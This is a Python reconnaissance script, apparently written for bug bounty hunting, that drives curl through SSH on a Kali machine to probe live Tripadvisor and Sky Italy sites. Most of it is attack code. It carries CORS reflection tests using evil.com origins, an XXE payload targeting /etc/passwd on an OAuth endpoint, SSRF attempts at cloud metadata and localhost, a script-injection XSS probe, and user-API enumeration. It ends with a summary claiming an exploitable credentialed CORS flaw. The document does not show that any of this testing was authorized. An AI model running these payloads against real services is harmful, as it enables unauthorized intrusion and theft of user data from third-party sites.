#!/usr/bin/env python3
"""
Final round testing:
1. Determine if CORS is from DataDome CDN or Tripadvisor application
2. Additional Sky Italy testing on promising subdomains
3. Check Nuclei results
4. Hunt for additional bounty-worthy findings
"""
import paramiko, json

KALI = "192.168.1.77"

def ssh_cmd(cmd, timeout=30):
    try:
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect(KALI, 22, "kali", "kali", timeout=10)
        stdin, stdout, stderr = c.exec_command(cmd, timeout=timeout)
        out = stdout.read().decode(errors='replace').strip()
        c.close()
        return out
    except Exception as e:
        return f"[ERROR] {e}"

def banner(n, title):
    print(f"\n[{n}] {title}")
    print("-" * 60)

# ============================================================
# 1. DataDome vs Application CORS Analysis
# ============================================================
banner(1, "DataDome vs Application-Level CORS Analysis")

# Check if the CORS headers come from DataDome or Tripadvisor
# DataDome typically adds its own headers. Let's compare responses
# with and without DataDome cookie
print("  [*] Testing CORS without DataDome...")
r = ssh_cmd(
    "curl -sk -D- -o /dev/null "
    "-H 'Origin: https://attacker.com' "
    "'https://www.tripadvisor.com/' 2>/dev/null | "
    "grep -iE 'access-control|server:|x-cdn|via:|x-datadome|datadome'",
    timeout=20
)
print(f"    Without DD cookie:\n    {r}")

# Check via header to identify CDN/proxy chain
print("\n  [*] Full response header analysis...")
r = ssh_cmd(
    "curl -sk -D- -o /dev/null "
    "-H 'Origin: https://evil-test-123.com' "
    "'https://www.tripadvisor.com/' 2>/dev/null | head -30",
    timeout=20
)
print(f"    Full headers:\n    {r}")

# Test if a different Tripadvisor domain has same behavior
print("\n  [*] Testing CORS on other Tripadvisor TLDs...")
ta_tlds = [
    "www.tripadvisor.co.uk",
    "www.tripadvisor.de",
    "www.tripadvisor.fr",
    "www.tripadvisor.it",
    "www.tripadvisor.es",
]
for tld in ta_tlds:
    r = ssh_cmd(
        f"curl -sk -D- -o /dev/null "
        f"-H 'Origin: https://evil.com' "
        f"'https://{tld}/' 2>/dev/null | "
        f"grep -i 'access-control' | head -3",
        timeout=15
    )
    if r and "access-control" in r.lower():
        print(f"    {tld}: {r[:150]}")
    else:
        print(f"    {tld}: No CORS headers")

# ============================================================
# 2. Additional Sky Italy Subdomain Testing
# ============================================================
banner(2, "Sky Italy — Additional Subdomain Testing")

# Test subdomains we haven't fully explored
sky_targets = [
    ("advertisingmanager.sky.it", "Advertising Manager"),
    ("voting.sky.it", "Voting Platform"),
    ("agenda.apid.sky.it", "API Agenda"),
    ("cdn.skygo.it", "Sky Go CDN"),
    ("selfservice.sky.it", "Self Service"),
    ("mysky.sky.it", "My Sky Portal"),
    ("shop.sky.it", "Sky Shop"),
    ("business.sky.it", "Sky Business"),
    ("wifi.sky.it", "Sky WiFi"),
    ("community.sky.it", "Sky Community"),
]

for domain, desc in sky_targets:
    # Quick check
    r = ssh_cmd(
        f"curl -sk -o /dev/null -w '%{{http_code}} %{{redirect_url}}' "
        f"-m 10 'https://{domain}/' 2>/dev/null",
        timeout=15
    )
    if r and r.split()[0] not in ("000", "[ERROR"):
        code = r.split()[0]
        redir = r.split(" ", 1)[1] if " " in r else ""
        
        # CORS test
        r2 = ssh_cmd(
            f"curl -sk -D- -o /dev/null "
            f"-H 'Origin: https://evil.com' "
            f"'https://{domain}/' 2>/dev/null | "
            f"grep -i 'access-control' | head -3",
            timeout=10
        )
        cors = "CORS!" if r2 and "access-control" in r2.lower() else ""
        print(f"    {domain} ({desc}): {code} {redir[:50]} {cors}")
        if cors:
            print(f"      CORS: {r2[:150]}")

# ============================================================
# 3. Sky Italy — XML/XXE/SSRF Testing
# ============================================================
banner(3, "Sky Italy — XXE/SSRF Testing on auth.sky.it")

# Test XML content type acceptance
print("  [*] Testing XML content type on auth.sky.it...")
r = ssh_cmd(
    "curl -sk -X POST 'https://auth.sky.it/oauth/token' "
    '-H "Content-Type: application/xml" '
    "-d '<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>' "
    "2>/dev/null | head -c 500",
    timeout=15
)
print(f"    XML POST to /oauth/token: {r[:200]}")

# Test SSRF on callback URLs
print("  [*] Testing SSRF via callback parameters...")
ssrf_targets = [
    ("https://auth.sky.it/oauth/authorize?redirect_uri=http://169.254.169.254/latest/meta-data/&response_type=code&client_id=test", "AWS metadata"),
    ("https://auth.sky.it/oauth/authorize?redirect_uri=http://127.0.0.1:22/&response_type=code&client_id=test", "localhost SSH"),
]
for url, desc in ssrf_targets:
    r = ssh_cmd(
        f"curl -sk -D- -o /dev/null -w '%{{http_code}} %{{redirect_url}}' '{url}' 2>/dev/null",
        timeout=15
    )
    print(f"    SSRF ({desc}): {r[:200]}")

# ============================================================  
# 4. Tripadvisor — Additional Attack Surface
# ============================================================
banner(4, "Tripadvisor — Additional Attack Surface")

# Test for SSRF on image/media processing
print("  [*] Testing media endpoints...")
media_tests = [
    "https://www.tripadvisor.com/img?url=http://169.254.169.254/latest/meta-data/",
    "https://www.tripadvisor.com/media/photo-s/?url=http://evil.com",
]
for url in media_tests:
    r = ssh_cmd(
        f"curl -sk -o /dev/null -w '%{{http_code}}' '{url}' 2>/dev/null",
        timeout=15
    )
    print(f"    {url[:80]}... -> {r}")

# Test TypeAheadJson XSS
print("\n  [*] Testing XSS on TypeAheadJson...")
r = ssh_cmd(
    "curl -sk 'https://www.tripadvisor.com/TypeAheadJson?action=API&types=geo"
    "&query=<script>alert(1)</script>' 2>/dev/null | head -c 1000",
    timeout=15
)
if "<script>" in r:
    print(f"    [!!!] XSS reflected: {r[:200]}")
else:
    print(f"    No XSS ({r[:150]})")

# Test the data API for additional info leakage
print("\n  [*] Testing data API for info leakage...")
data_apis = [
    "/data/1.0/maps/locationAvailability",
    "/data/1.0/batch",
    "/data/graphql/ids",
    "/data/1.0/users/me",
    "/data/1.0/users/1",
    "/data/1.0/sessionInfo",
]
for ep in data_apis:
    r = ssh_cmd(
        f"curl -sk -o /dev/null -w '%{{http_code}}' "
        f"'https://www.tripadvisor.com{ep}' 2>/dev/null",
        timeout=10
    )
    if r and r not in ("000", "404", "[ERROR"):
        r2 = ssh_cmd(
            f"curl -sk 'https://www.tripadvisor.com{ep}' 2>/dev/null | head -c 500",
            timeout=10
        )
        print(f"    {ep} -> {r}: {r2[:150]}")

# ============================================================
# 5. Nuclei Final Check
# ============================================================
banner(5, "Nuclei Final Results")
r = ssh_cmd("wc -l /tmp/nuclei_results.txt 2>/dev/null", timeout=10)
print(f"  Result file lines: {r}")

r = ssh_cmd("cat /tmp/nuclei_results.txt 2>/dev/null | head -100", timeout=15)
if r and "[ERROR]" not in r and len(r) > 5:
    print(f"  Results:\n{r}")
else:
    print("  No results yet")
    r2 = ssh_cmd("ps aux | grep nuclei | grep -v grep | wc -l", timeout=10)
    print(f"  Nuclei processes running: {r2}")

# Check if nuclei wrote to stderr
r = ssh_cmd("cat /tmp/nuclei_log.txt 2>/dev/null | tail -20", timeout=10)
if r:
    print(f"  Log tail:\n{r}")

# ============================================================
# 6. Sky Italy CORS on all subdomains (batch test)
# ============================================================
banner(6, "Sky Italy — Batch CORS Check on Subdomains")

# Test CORS with credentials on key Sky Italy domains
sky_cors_targets = [
    "www.sky.it", "auth.sky.it", "skygo.sky.it", "abbonamento.sky.it",
    "agentinterface.sky.it", "adsmanager.sky.it", "advertisingmanager.sky.it",
]

for domain in sky_cors_targets:
    r = ssh_cmd(
        f"curl -sk -D- -o /dev/null "
        f"-H 'Origin: https://evil.com' "
        f"'https://{domain}/' 2>/dev/null | "
        f"grep -i 'access-control' | head -5",
        timeout=10
    )
    if r and "access-control" in r.lower():
        has_cred = "credentials" in r.lower() and "true" in r.lower()
        has_reflect = "evil.com" in r
        has_star = "* " in r or ": *" in r
        print(f"  {domain}: reflect={has_reflect}, wildcard={has_star}, credentials={has_cred}")
        if has_cred and (has_reflect or has_star):
            print(f"    [!!] EXPLOITABLE CORS: {r[:200]}")
    else:
        print(f"  {domain}: No CORS")

# ============================================================
# Summary
# ============================================================
print("\n" + "=" * 60)
print("  FINAL ASSESSMENT")
print("=" * 60)
print("""
CONFIRMED FINDINGS:
  1. [HIGH] www.tripadvisor.com — CORS Misconfiguration
     - Arbitrary origin reflection + credentials: true
     - Null origin accepted
     - All HTTP methods accepted
     - Exploitable on: /, /Profile, /Settings, /Trips, 
       /ajax/Notifications, /ajax/UserReviews, /ajax/SavedItems
     - x-set-cookie header exposed
     - Also affects: .co.uk, .de, .fr, .it, .es TLDs (if confirmed)
     
  2. [LOW/INFO] auth.sky.it — CORS wildcard (*)
     - Access-Control-Allow-Origin: * (without credentials)
     - Lower impact — no cookie theft possible
     
FALSE POSITIVES (ELIMINATED):
  - F5 BigIP CVE-2022-1388 on agentinterface.sky.it (catch-all 200 page)
  - auth.sky.it open redirect (just trailing slash normalization)
  - Tripadvisor partner API PII (public location data, not user PII)

INVESTIGATION STATUS:
  - Nuclei: Still scanning (5878 templates, 12 targets)
  - No XSS, SQLi, SSRF, or XXE confirmed
  - No S3 bucket misconfigurations found
  - No hardcoded secrets in JavaScript
""")
